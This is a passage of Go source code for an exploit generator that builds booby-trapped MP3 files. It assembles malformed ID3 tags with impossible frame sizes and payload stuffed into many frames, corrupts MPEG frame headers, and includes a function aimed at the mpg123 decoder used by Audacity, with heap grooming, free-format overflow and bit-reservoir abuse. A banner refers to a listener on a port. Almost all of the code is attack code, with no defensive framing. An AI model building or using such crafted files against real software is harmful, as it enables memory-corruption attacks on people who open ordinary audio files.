	fmt.Println("║          MPEG2.5, corrupt headers, pipe underrun           ║")
	fmt.Println("║                                                          ║")
	fmt.Printf("║  Listener: ./ID3c --port %d                             ║\n", port)
	fmt.Println("╚══════════════════════════════════════════════════════════╝")
}

// ================================================================
// MALFORMED ID3 TAG BUILDER
// ================================================================

func buildMalformedID3Tag(payload []byte) []byte {
	var body []byte

	// Frame 1: COMM with payload
	body = append(body, buildRawFrame("COMM", createCOMMData(string(payload)))...)

	// Frame 2: TIT2 — oversized (claims 256KB, actual 4KB)
	tit2Hdr := make([]byte, 10)
	copy(tit2Hdr[0:4], "TIT2")
	binary.BigEndian.PutUint32(tit2Hdr[4:8], 0x00040000)
	tit2Hdr[8] = 0x80
	tit2Hdr[9] = 0x40
	body = append(body, tit2Hdr...)
	tit2Data := make([]byte, 4096)
	for i := range tit2Data {
		tit2Data[i] = byte(i & 0xFF)
	}
	body = append(body, tit2Data...)

	// Frame 3: WXXX with payload in URL
	wxxxData := []byte{0x00, 'P', 'a', 'y', 'l', 'o', 'a', 'd', 0x00}
	wxxxData = append(wxxxData, payload...)
	if len(wxxxData) < 4096 {
		wxxxData = append(wxxxData, make([]byte, 4096-len(wxxxData))...)
	}
	body = append(body, buildRawFrame("WXXX", wxxxData)...)

	// Frame 4: APIC with payload as "image data"
	apicData := []byte{0x00, 'i', 'm', 'a', 'g', 'e', '/', 'j', 'p', 'e', 'g', 0x00, 0x03, 'C', 'o', 'v', 'e', 'r', 0x00}
	apicData = append(apicData, payload...)
	apicData = append(apicData, 0xFF, 0xD8, 0xFF, 0xE0)
	if len(apicData) < 8192 {
		apicData = append(apicData, make([]byte, 8192-len(apicData))...)
	}
	body = append(body, buildRawFrame("APIC", apicData)...)

	// Frame 5: PRIV with 0x7FFFFFFF size
	privHdr := make([]byte, 10)
	copy(privHdr[0:4], "PRIV")
	binary.BigEndian.PutUint32(privHdr[4:8], 0x7FFFFFFF)
	body = append(body, privHdr...)
	body = append(body, []byte("exploit\x00")...)
	body = append(body, payload...)

	// Frame 6: MCDI with payload
	mcdiData := make([]byte, 2048+len(payload))
	copy(mcdiData, payload)
	body = append(body, buildRawFrame("MCDI", mcdiData)...)

	// Frames 7-11: 5 duplicate COMM (parser confusion)
	for i := 0; i < 5; i++ {
		overflow := make([]byte, 2048)
		for j := range overflow {
			overflow[j] = byte(0x41 + (j % 26))
		}
		body = append(body, buildRawFrame("COMM", createCOMMData(string(overflow)))...)
	}

	// Frame 12: USER with payload
	userData := []byte{0x00, 'e', 'n', 'g'}
	userData = append(userData, payload...)
	if len(userData) < 4096 {
		userData = append(userData, make([]byte, 4096-len(userData))...)
	}
	body = append(body, buildRawFrame("USER", userData)...)

	// Frame 13: OWNE with payload
	owneData := []byte{0x00, '2', '0', '2', '4', 0x00, 'C', 'y', 'b', 'e', 'r', 0x00}
	owneData = append(owneData, payload...)
	if len(owneData) < 2048 {
		owneData = append(owneData, make([]byte, 2048-len(owneData))...)
	}
	body = append(body, buildRawFrame("OWNE", owneData)...)

	// Frame 14: COMR
	comrData := []byte{0x00, 'U', 'S', 'D', 0x00, '2', '0', '2', '4', 0x00, 'h', 't', 't', 'p', 's', ':', '/', '/', 'x', '.', 'c', 'o', 'm', 0x00}
	comrData = append(comrData, payload...)
	if len(comrData) < 4096 {
		comrData = append(comrData, make([]byte, 4096-len(comrData))...)
	}
	body = append(body, buildRawFrame("COMR", comrData)...)

	// Frame 15: RVA2
	rva2Data := []byte{0x00, 0x00, 0x01}
	rva2Data = append(rva2Data, payload...)
	body = append(body, buildRawFrame("RVA2", rva2Data)...)

	// Frame 16: EQU2
	equ2Data := []byte{0x00}
	equ2Data = append(equ2Data, []byte("bass\x00")...)
	equ2Data = append(equ2Data, payload...)
	body = append(body, buildRawFrame("EQU2", equ2Data)...)

	// Build ID3 header
	hdr := make([]byte, 10)
	copy(hdr[0:3], "ID3")
	hdr[3] = 3
	hdr[4] = 0
	hdr[5] = 0x80 // unsynchronisation
	sync := encodeSyncsafe(uint32(len(body)))
	copy(hdr[6:10], sync)

	var tag []byte
	tag = append(tag, hdr...)
	tag = append(tag, body...)

	// Append stacked second ID3 tag
	tag = append(tag, hdr...)
	truncated := len(body)
	if truncated > 1024 {
		truncated = 1024
	}
	tag = append(tag, body[:truncated]...)

	// Xing/VBR header with payload in TOC
	tag = append(tag, []byte("Xing")...)
	tag = append(tag, 0x00, 0x00, 0x00, 0x0F)
	tag = append(tag, 0xFF, 0xFF, 0xFF, 0xFF)
	tag = append(tag, 0xFF, 0xFF, 0xFF, 0xFF)
	toc := make([]byte, 100)
	n := copy(toc, payload)
	for i := n; i < 100; i++ {
		toc[i] = byte(i * 255 / 100)
	}
	tag = append(tag, toc...)
	tag = append(tag, 0xFF, 0xFF)

	// LAME tag
	lame := make([]byte, 36)
	copy(lame[:9], "LAME3.99")
	if len(payload) > 0 {
		pn := copy(lame[9:], payload)
		for i := pn; i < 27; i++ {
			lame[9+i] = 0x90
		}
	}
	tag = append(tag, lame...)

	return tag
}

func buildRawFrame(id string, data []byte) []byte {
	hdr := make([]byte, 10)
	copy(hdr[0:4], []byte(id))
	binary.BigEndian.PutUint32(hdr[4:8], uint32(len(data)))
	var frame []byte
	frame = append(frame, hdr...)
	frame = append(frame, data...)
	return frame
}

// ================================================================
// MPEG FRAME CORRUPTION
// ================================================================

func corruptMPEGFrames(audioData []byte, payload []byte) []byte {
	frames := parseMPEGFramesSimple(audioData)
	if len(frames) == 0 {
		return audioData
	}

	plen := len(payload)
	result := make([]byte, 0, len(audioData)+4096)
	pos := 0

	for i, frame := range frames {
		f := make([]byte, len(frame))
		copy(f, frame)

		// Don't corrupt the last few frames so decoder can finish
		if i >= len(frames)-3 {
			result = append(result, f...)
			continue
		}

		switch i % 7 {
		case 0:
			// Corrupt bitrate to reserved value (15)
			f[2] = (f[2] & 0x0F) | 0xF0
		case 1:
			// Inject payload into frame body
			mid := (len(f) - 10) / 2
			end := mid + plen
			if end > len(f) {
				end = len(f)
			}
			copy(f[mid:end], payload[:end-mid])
		case 2:
			// Corrupt sample rate to reserved (11)
			f[2] |= 0x0C
		case 3:
			// Flip padding/private bits + XOR payload into granule
			f[2] ^= 0x03
			for j := 4; j < imin(len(f), 4+plen*4); j++ {
				f[j] = payload[(j-4)%plen] ^ 0x55
			}
		case 4:
			// Free-format bitrate (index 0) — forces huge scan
			f[2] = (f[2] & 0xF0) | (f[2] & 0x0F &^ 0x0E)
			f[2] = (f[2] & 0xF0) // zero out bitrate field
		case 5:
			// Force joint stereo + inject payload in ancillary
			f[3] = (f[3] & 0xC0) | 0xC0 // joint stereo + mode ext
			if len(f) > 20 {
				copy(f[len(f)-plen:], payload)
			}
		case 6:
			// Duplicate frame (confuse frame counter)
			result = append(result, f...)
			// fall through to also add original
		}
		result = append(result, f...)
	}

	// Append any remaining data after parsed frames
	if pos < len(audioData) {
		result = append(result, audioData[pos:]...)
	}

	return result
}

func parseMPEGFramesSimple(data []byte) [][]byte {
	var frames [][]byte
	pos := 0
	for pos < len(data)-4 {
		// Look for MPEG sync word: 0xFFE0
		if data[pos] == 0xFF && (data[pos+1]&0xE0) == 0xE0 {
			// Calculate frame size
			frameSize := calcFrameSizeSimple(data[pos:])
			if frameSize <= 0 || pos+frameSize > len(data) {
				pos++
				continue
			}
			frames = append(frames, data[pos:pos+frameSize])
			pos += frameSize
		} else {
			pos++
		}
	}
	return frames
}

func calcFrameSizeSimple(header []byte) int {
	if len(header) < 4 {
		return 0
	}

	version := (header[1] >> 3) & 0x03
	layer := (header[1] >> 1) & 0x03
	bitrateIdx := (header[2] >> 4) & 0x0F
	sampleIdx := (header[2] >> 2) & 0x03
	padding := (header[2] >> 1) & 0x01

	// MPEG1 bitrate table for Layer III (kbps)
	mpeg1L3 := [16]int{0, 32, 40, 48, 56, 64, 80, 96, 112, 128, 160, 192, 224, 256, 320, 0}
	sampleRates := [4]int{44100, 48000, 32000, 0}

	var bitrate, sampleRate int

	if version == 3 { // MPEG1
		bitrate = mpeg1L3[bitrateIdx]
	} else if version == 2 { // MPEG2
		mpeg2L3 := [16]int{0, 8, 16, 24, 32, 40, 48, 56, 64, 80, 96, 112, 128, 144, 160, 0}
		bitrate = mpeg2L3[bitrateIdx]
	} else {
		return 0 // MPEG2.5 or reserved
	}

	if sampleIdx >= 3 {
		return 0
	}
	sampleRate = sampleRates[sampleIdx]

	if bitrate == 0 || sampleRate == 0 {
		return 0
	}

	// Layer III
		if layer == 1 {
			return int(144*1000*bitrate/sampleRate) + int(padding)
	}
	return 0
}

func imin(a, b int) int {
	if a < b {
		return a
	}
	return b
}

// ================================================================
// AUDACITY-SPECIFIC EXPLOIT BUILDER
// Targets: mpg123/libmpg123 via mod-mpg123.so in Audacity
// ================================================================

func buildAudacityExploit(audioData []byte, payload []byte) []byte {
	plen := len(payload)

	// Phase 1: Start with 200 frames of normal payloaded audio
	// (decoder allocates buffers, payload bytes are now in heap)
	frames := parseMPEGFramesSimple(audioData)
	normalCount := 200
	if normalCount > len(frames) {
		normalCount = len(frames)
	}

	var out []byte
	for i := 0; i < normalCount; i++ {
		out = append(out, frames[i]...)
	}

	// Phase 2: Format switching — forces decoder to realloc buffers
	// Switch between sample rates and channel modes to trigger alloc/free cycles
	fmt.Println("    Generando format switching cycles...")
	for cycle := 0; cycle < 5; cycle++ {
		// 20 frames at 22050Hz mono (smaller buffers — old ones get freed)
		for i := 0; i < 20; i++ {
			out = append(out, buildSyntheticFrame(22050, 1, 64, payload)...)
		}
		// 20 frames at 44100Hz stereo (new buffer allocations)
		for i := 0; i < 20; i++ {
			out = append(out, buildSyntheticFrame(44100, 2, 128, payload)...)
		}
		// 20 frames at 48000Hz stereo
		for i := 0; i < 20; i++ {
			out = append(out, buildSyntheticFrame(48000, 2, 192, payload)...)
		}
	}

	// Phase 3: Free-format frame overflow (64KB of payload)
	fmt.Println("    Generando free-format frame overflow...")
	out = append(out, buildFreeFormatPayload(payload)...)

	// Phase 4: Bit reservoir abuse — main_data_begin pointing backward
	fmt.Println("    Generando bit reservoir abuse...")
	for i := 0; i < 50; i++ {
		out = append(out, buildReservoirAbuseFrame(payload, i)...)
	}

	// Phase 5: Erratic frame sizes (underrun trigger)
	fmt.Println("    Generando erratic frames (underrun)...")
	for i := 0; i < 100; i++ {
		switch i % 8 {
		case 0:
			// Tiny frame: 320kbps, 48kHz, mono
			out = append(out, buildSyntheticFrame(48000, 1, 320, payload)...)
		case 1:
			// Huge stretched frame (slow bitrate, low sample rate)
			out = append(out, buildSyntheticFrame(8000, 2, 8, payload)...)
		case 2:
			// Normal payloaded
			out = append(out, buildSyntheticFrame(44100, 2, 128, payload)...)
		case 3:
			// Free-format with payload
			out = append(out, buildFreeFormatPayload(payload)...)
		case 4:
			// MPEG2.5 8kHz mono (unusual — may confuse decoder)
			out = append(out, buildMPEG25Frame(payload)...)
		case 5:
			// Random-ish corruption frame
			out = append(out, buildCorruptFrame(payload)...)
		case 6:
			// Payload-dense frame
			pf := buildSyntheticFrame(44100, 2, 256, nil)
			for j := 10; j < imin(len(pf), 10+plen); j++ {
				pf[j] = payload[(j-10)%plen]
			}
			out = append(out, pf...)
		case 7:
			// Normal frame (give decoder a breather)
			if len(frames) > 0 {
				out = append(out, frames[i%len(frames)]...)
			}
		}
	}

	// Phase 6: Append remaining normal frames so decoder finishes
	fmt.Println("    Agregando frames normales finales...")
	remaining := len(frames) - normalCount
	if remaining > 0 {
		start := normalCount
		if start >= len(frames) {
			start = 0
		}
		for i := start; i < len(frames); i++ {
			out = append(out, frames[i]...)
		}
	}

	fmt.Printf("    Exploit MP3: %d bytes\n", len(out))
	return out
}

func buildSyntheticFrame(sampleRate, channels, bitrate int, payload []byte) []byte {
	var version, srIdx byte
	switch sampleRate {
	case 44100:
		version = 3; srIdx = 0 // MPEG1
	case 48000:
		version = 3; srIdx = 1
	case 32000:
		version = 3; srIdx = 2
	case 22050:
		version = 2; srIdx = 0 // MPEG2
	case 24000:
		version = 2; srIdx = 1
	case 16000:
		version = 2; srIdx = 2
	case 8000:
		version = 0; srIdx = 0 // MPEG2.5
	default:
		version = 3; srIdx = 0
	}

	// Find bitrate index for Layer III
	brIdx := bitrateToIdx(bitrate, version == 3)

	// Frame header
	header := []byte{
		0xFF,
		0xFB | (version << 3) | (0 << 1), // sync + version + layer III + no CRC
		(brIdx << 4) | (srIdx << 2) | 0x00,
		0x00, // no padding, private=0, channel mode=stereo
	}

	// Calculate frame size
	frameSize := calcFrameSizeSimple(header)
	if frameSize <= 0 {
		frameSize = 417 // default for 128kbps/44100
	}

	frame := make([]byte, frameSize)
	copy(frame, header)

	// Fill body with payload pattern
	if payload != nil {
		for i := 4; i < frameSize; i++ {
			frame[i] = payload[i%len(payload)] ^ byte(i&0xFF)
		}
	} else {
		for i := 4; i < frameSize; i++ {
			frame[i] = byte(i & 0xFF)
		}
	}

	return frame
}

func bitrateToIdx(br int, isMPEG1 bool) byte {
	if isMPEG1 {
		table := []int{0, 32, 40, 48, 56, 64, 80, 96, 112, 128, 160, 192, 224, 256, 320, 0}
		for i, v := range table {
			if v == br {
				return byte(i)
			}
		}
		for i := 14; i >= 1; i-- {
			if table[i] <= br {
				return byte(i)
			}
		}
	} else {
		table := []int{0, 8, 16, 24, 32, 40, 48, 56, 64, 80, 96, 112, 128, 144, 160, 0}
		for i, v := range table {
			if v == br {
				return byte(i)
			}
		}
	}
	return 1
}

func buildFreeFormatPayload(payload []byte) []byte {
	// Free-format frame: bitrate index = 0
	// Header: MPEG1 Layer III, free-format, 44100Hz, joint stereo
	header := []byte{0xFF, 0xFB, 0x00, 0xC0}

	// 64KB of payload (decoder must scan for next sync)
	frameSize := 65536
	frame := make([]byte, frameSize)
	copy(frame, header)

	// Fill with payload, avoiding accidental sync words
	for i := 4; i < frameSize; i++ {
		frame[i] = payload[i%len(payload)]
		if frame[i] == 0xFF {
			frame[i] = 0xFE // break sync word pattern
		}
	}

	// Append a sync word at the end so decoder knows frame is done
	frame = append(frame, 0xFF, 0xFB, 0x90, 0x00)
	return frame
}

func buildReservoirAbuseFrame(payload []byte, idx int) []byte {
	header := []byte{0xFF, 0xFB, 0x90, 0x00}

	frameSize := 417 // typical 128kbps
	frame := make([]byte, frameSize)
	copy(frame, header)

	// Set main_data_begin to alternate between 0 and 511
	// main_data_begin is in the first 9 bits of side info
	// For MPEG1 stereo: side_info starts at byte 4, 17 bytes
	mainDataBegin := uint16(idx%2) * 511
	frame[4] = byte(mainDataBegin >> 1)
	frame[5] = byte((mainDataBegin & 0x01) << 7)

	// Fill rest with payload
	for i := 6; i < frameSize; i++ {
		frame[i] = payload[i%len(payload)]
	}

	return frame
}

func buildMPEG25Frame(payload []byte) []byte {
	// MPEG2.5: version bits = 00
	header := []byte{0xFF, 0xE0 | (0 << 3) | (0 << 1), 0x04, 0x00} // 8kbps, 8kHz, mono
	frame := make([]byte, len(header)+200)
	copy(frame, header)
	for i := len(header); i < len(frame); i++ {
		frame[i] = payload[i%len(payload)]
	}
	return frame
}

func buildCorruptFrame(payload []byte) []byte {
	// Totally corrupt but valid-looking sync
	frame := make([]byte, 512)
	frame[0] = 0xFF
	frame[1] = 0xFB
	frame[2] = 0xF0 | (byte(rand.Intn(14)+1) << 4) // random-ish bitrate
	frame[3] = byte(rand.Intn(4)) << 6
	for i := 4; i < len(frame); i++ {
		frame[i] = payload[i%len(payload)] ^ byte(rand.Intn(256))
	}
	return frame
}
